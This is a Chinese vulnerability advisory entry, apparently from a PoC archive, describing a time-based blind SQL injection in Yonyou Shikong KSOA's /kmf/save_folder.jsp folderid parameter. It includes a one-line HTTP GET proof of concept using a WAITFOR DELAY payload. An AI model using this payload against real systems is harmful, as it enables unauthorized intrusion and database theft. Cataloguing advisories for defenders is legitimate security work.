---
title: 用友时空KSOA /kmf/save_folder.jsp SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 用友
product: 用友时空KSOA
published: '2026-03-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/S-LkPgJ2w5z8Xa-TLf_ySmoie3Xun1AznpeufgqDqeJQkD41c3GVELCl3VEoaeGDcjLGCrGkO-GFFYMuYQnXcg-26FdrWT6IBZA-D1XiT2_O
references:
- https://avd.aliyun.com/detail?id=AVD-2026-1177
- https://cve.imfht.com/detail/CVE-2026-1177
- https://www.gm7.org/archives/42321
- https://security.zone.ci/secarticles/wx/497701.html
- https://cve.imfht.com/detail/CVE-2026-1177?lang=en
- https://www.cisa.gov/news-events/bulletins/sb26-026
---

# 用友时空KSOA /kmf/save_folder.jsp SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S-LkPgJ2w5z8Xa-TLf_ySmoie3Xun1AznpeufgqDqeJQkD41c3GVELCl3VEoaeGDcjLGCrGkO-GFFYMuYQnXcg-26FdrWT6IBZA-D1XiT2_O) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：用友时空KSOA
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

用友时空KSOA的/kmf/save_folder.jsp页面folderid参数存在SQL时间盲注漏洞，攻击者通过folderid参数注入恶意SQL语句，利用WAITFOR DELAY实现延时响应，可进一步获取数据库敏感信息，系统面临被篡改或敏感信息泄露的风险。

## PoC

```http
GET /kmf/save_folder.jsp?folderid=%27%3bWAITFOR+DELAY+%270%3a0%3a3%27-- HTTP/1.1
```

独立文件：[`pocs/2026/2026_用友时空ksoa-kmf-save-folder-jsp-sql-注入漏洞.http`](../../pocs/2026/2026_用友时空ksoa-kmf-save-folder-jsp-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://avd.aliyun.com/detail?id=AVD-2026-1177
- https://cve.imfht.com/detail/CVE-2026-1177
- https://www.gm7.org/archives/42321
- https://security.zone.ci/secarticles/wx/497701.html
- https://cve.imfht.com/detail/CVE-2026-1177?lang=en
- https://www.cisa.gov/news-events/bulletins/sb26-026
